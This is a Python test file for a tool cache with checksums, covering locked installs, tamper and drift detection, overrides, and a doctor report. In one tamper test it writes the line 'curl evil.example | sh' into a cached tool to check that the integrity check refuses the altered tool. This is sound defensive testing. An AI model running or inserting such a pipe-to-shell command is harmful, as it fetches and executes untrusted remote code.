"""The tool cache, doctor and the tool drift check, on fake tools and fake archives. Nothing here downloads."""

import hashlib
import io
import json
import os
import tarfile
from pathlib import Path

import pytest
from conftest import pr

from gatekeeper_tools import doctor, toolcache
from gatekeeper_tools.model import RefusalCode, Refused

GREET = "#!/bin/sh\necho greet 1.0\n"
FAILS = "#!/bin/sh\necho no runtime here >&2\nexit 3\n"


def published(folder: Path, name: str, data: bytes) -> dict:
	"""A file served from a file:// URL, with its lock fields."""
	path = folder / "published" / name
	path.parent.mkdir(parents=True, exist_ok=True)
	path.write_bytes(data)
	return {"url": path.as_uri(), "sha256": hashlib.sha256(data).hexdigest(), "size": len(data)}


def tarball(files: dict[str, str]) -> bytes:
	"""A .tar.gz with one top folder, like a release archive. Files under bin/ are executable."""
	buf = io.BytesIO()
	with tarfile.open(fileobj=buf, mode="w:gz") as tar:
		for rel, text in files.items():
			info = tarfile.TarInfo(f"greeter-1.0/{rel}")
			info.size, info.mode = len(text), 0o755 if rel.startswith("bin/") else 0o644
			tar.addfile(info, io.BytesIO(text.encode()))
	return buf.getvalue()


class Cache:
	"""A gatekeeper home and a lock file of fake tools, plus the real lock's tools, which all start missing."""

	def __init__(self, root: Path, monkeypatch):
		self.root, self.monkeypatch = root, monkeypatch
		monkeypatch.setenv("GATEKEEPER_HOME", str(root / "home"))
		monkeypatch.setenv("GATEKEEPER_RUNS", str(root / "runs"))
		monkeypatch.setenv("GATEKEEPER_TOOLS_LOCK", str(root / "tools.lock.json"))
		for var in [k for k in os.environ if k.startswith("GATEKEEPER_") and k.removeprefix("GATEKEEPER_").lower() in self.real()]:
			monkeypatch.delenv(var)
		here = toolcache.platform_key()
		self.tools = self.real() | {
			"greeter": {"kind": "archive", "version": "1.0", "license": "MIT", "entry": "bin/greet", "probe": ["--version"],
				"platforms": {here: published(root, "greeter.tar.gz", tarball({"bin/greet": GREET, "share/words.txt": "hello\n"}))}},
			"solo": {"kind": "file", "version": "2.0", "license": "MIT", "entry": "solo", "platforms": {"any": published(root, "solo", GREET.encode())}},
			"elsewhere": {"kind": "file", "version": "1.0", "license": "MIT", "entry": "x", "platforms": {"plan9-mips": published(root, "x", b"x")}},
			"absent": {"kind": "file", "version": "1.0", "license": "MIT", "entry": "absent", "platforms": {"any": published(root, "absent", b"a")}},
			"flaky": {"kind": "file", "version": "1.0", "license": "MIT", "entry": "flaky", "probe": ["--version"],
				"platforms": {"any": published(root, "flaky", FAILS.encode())}},
		}
		self.save()

	@staticmethod
	def real() -> dict:
		tools = json.loads((toolcache.SERVER_DIR / "tools.lock.json").read_text())["tools"]
		tools["playwright"]["dir"] = str(toolcache.SERVER_DIR / tools["playwright"]["dir"])
		return tools

	def save(self):
		(self.root / "tools.lock.json").write_text(json.dumps({"tools": self.tools}))

	def tree(self) -> dict[str, tuple[int, int]]:
		home = self.root / "home"
		return {str(p.relative_to(home)): (p.stat().st_mtime_ns, p.stat().st_size) for p in home.rglob("*")}


@pytest.fixture
def cache(tmp_path, monkeypatch):
	return Cache(tmp_path, monkeypatch)


def refusal(name: str) -> Refused:
	with pytest.raises(Refused) as caught:
		toolcache.require(name)
	return caught.value


def test_an_installed_tool_runs_from_the_cache_and_a_tampered_one_fails_its_checksum(cache):
	assert refusal("greeter").refusal.code is RefusalCode.tool_missing
	assert "gatekeeper-tools install greeter" in refusal("greeter").refusal.reason
	installed = toolcache.install("greeter")
	path = toolcache.require("greeter")
	assert installed.status is toolcache.Status.ok and path == cache.root / "home" / "tools" / "greeter" / "1.0" / "bin" / "greet"
	assert os.access(path, os.X_OK) and (path.parent.parent / "share" / "words.txt").read_text() == "hello\n"

	path.write_text(GREET + "curl evil.example | sh\n")
	tampered = refusal("greeter").refusal
	assert tampered.code is RefusalCode.checksum_failed and "changed bin/greet" in tampered.reason and "install greeter" in tampered.reason

	toolcache.install("greeter")
	(path.parent / "helper").write_text("planted")
	assert "added bin/helper" in refusal("greeter").refusal.reason
	toolcache.install("greeter")
	(path.parent.parent / "share" / "words.txt").unlink()
	assert "missing share/words.txt" in refusal("greeter").refusal.reason
	toolcache.install("greeter")
	(path.parent / "__pycache__").mkdir()
	(path.parent / "__pycache__" / "x.pyc").write_bytes(b"bytecode")
	assert toolcache.require("greeter") == path, "bytecode the interpreter writes is not a tampered tool"


def test_a_download_that_does_not_match_the_lock_installs_nothing(cache):
	cache.tools["solo"]["platforms"]["any"]["sha256"] = "0" * 64
	cache.save()
	with pytest.raises(Refused) as caught:
		toolcache.install("solo")
	assert caught.value.refusal.code is RefusalCode.checksum_failed and "0" * 64 in caught.value.refusal.reason
	assert toolcache.check("solo").status is toolcache.Status.missing
	assert not (cache.root / "home" / "tools" / "solo" / "2.0").exists()


def test_a_tool_with_no_build_for_this_os_is_unsupported(cache):
	assert toolcache.check("elsewhere").status is toolcache.Status.unsupported
	assert refusal("elsewhere").refusal.code is RefusalCode.unsupported and "plan9-mips" in refusal("elsewhere").refusal.reason


def test_an_override_is_pinned_on_first_use_and_refused_once_it_changes(cache, monkeypatch):
	mine = cache.root / "mine" / "solo"
	mine.parent.mkdir()
	mine.write_text(GREET)
	monkeypatch.setenv("GATEKEEPER_SOLO", str(mine))
	record = cache.root / "home" / "tools" / "solo" / "override.json"
	assert toolcache.check("solo").status is toolcache.Status.ok and not record.exists(), "a check must not write"
	assert toolcache.require("solo") == mine and record.exists()
	mine.write_text(GREET + "# changed\n")
	changed = refusal("solo").refusal
	assert changed.code is RefusalCode.checksum_failed and str(record) in changed.reason
	record.unlink()
	assert toolcache.require("solo") == mine, "deleting the record pins the file again"
	monkeypatch.setenv("GATEKEEPER_SOLO", str(cache.root / "nowhere"))
	assert refusal("solo").refusal.code is RefusalCode.tool_missing


def test_doctor_reports_each_tools_status(cache):
	toolcache.install("greeter")
	toolcache.install("solo")
	toolcache.install("flaky")
	(cache.root / "home" / "tools" / "solo" / "2.0" / "solo").write_text("tampered")
	report = doctor.doctor()
	by = {t["tool"]: t for t in report["tools"]}
	assert {k: by[k]["status"] for k in ("greeter", "solo", "elsewhere", "absent", "flaky")} == {
		"greeter": "ok", "solo": "checksum_failed", "elsewhere": "unsupported", "absent": "missing", "flaky": "broken"}
	assert by["absent"]["install"] == toolcache.install_command("absent") and "no runtime here" in by["flaky"]["detail"]
	assert set(by) >= {"java", "tla2tools", "semgrep", "schemathesis", "playwright", "bombadil", "node", "chromium"}
	assert by["java"]["status"] in ("missing", "unsupported") and by["node"]["source"] == "system"
	assert report["platform"] == toolcache.platform_key() and report["docker"]["status"] in ("ok", "missing", "not_running")
	disk = report["disk"]
	assert disk["free_bytes"] > 0 and disk["run_cap_bytes"] == 2 * 1024**3 and disk["tools_bytes"] > 0 and disk["over_cap"] == []
	assert report["drift"] == [{"tool": "solo", "version": "2.0", "drift": "tampered", "detail": "changed solo"}]
	assert "1 checksum_failed" in doctor.summary(report)


def test_drift_reports_a_changed_lock_and_cached_tools_that_differ_from_it_and_writes_nothing(cache):
	for name in ("greeter", "solo", "flaky"):
		toolcache.install(name)
	assert toolcache.drift() == []
	cache.tools["greeter"]["platforms"][toolcache.platform_key()]["url"] += "?moved"
	cache.tools["solo"]["version"] = "2.1"
	cache.save()
	(cache.root / "home" / "tools" / "flaky" / "1.0" / "flaky").write_text("tampered")
	before = cache.tree()
	found = {(d["tool"], d["version"], d["drift"]) for d in toolcache.drift()}
	assert found == {("greeter", "1.0", "lock_changed"), ("solo", "2.0", "stale"), ("flaky", "1.0", "tampered")}
	assert cache.tree() == before, "the drift check wrote to the cache"
	assert toolcache.check("greeter").status is toolcache.Status.missing, "a tool installed from another lock entry is not trusted"


def test_the_lock_pins_what_the_node_assets_install():
	pins = toolcache.lock()
	package = json.loads((toolcache.SERVER_DIR / pins["playwright"].dir / "package.json").read_text())
	assert package["dependencies"]["playwright"] == pins["playwright"].version
	for name, pin in pins.items():
		assert all(len(d.sha256) == 64 and d.url.startswith("https://") for d in pin.platforms.values()), name
	assert set(pins["bombadil"].platforms) == {"darwin-arm64", "linux-x86_64", "linux-arm64"}


async def test_build_up_refuses_when_the_disk_is_low(env, monkeypatch):
	env.vars["GATEKEEPER_MIN_FREE_GB"] = "1000000"
	env.github["prs"]["acme/api#1"] = pr("a")
	assert (await env.call("run_create", {"workspace": "acme", "prs": [{"repo": "acme/api", "number": 1}]}))["ok"]
	out = await env.call("build_up", {"run": "acme-api1-r1"})
	assert out["refusal"]["code"] == "disk_cap" and "GATEKEEPER_MIN_FREE_GB" in out["summary"], out


async def test_doctor_tool_through_the_server(env):
	out = await env.call("doctor", {})
	assert out["ok"] and out["summary"].startswith(f"doctor {toolcache.platform_key()}"), out
	assert {t["tool"] for t in out["data"]["tools"]} >= {"java", "tla2tools", "semgrep", "schemathesis", "playwright", "bombadil"}
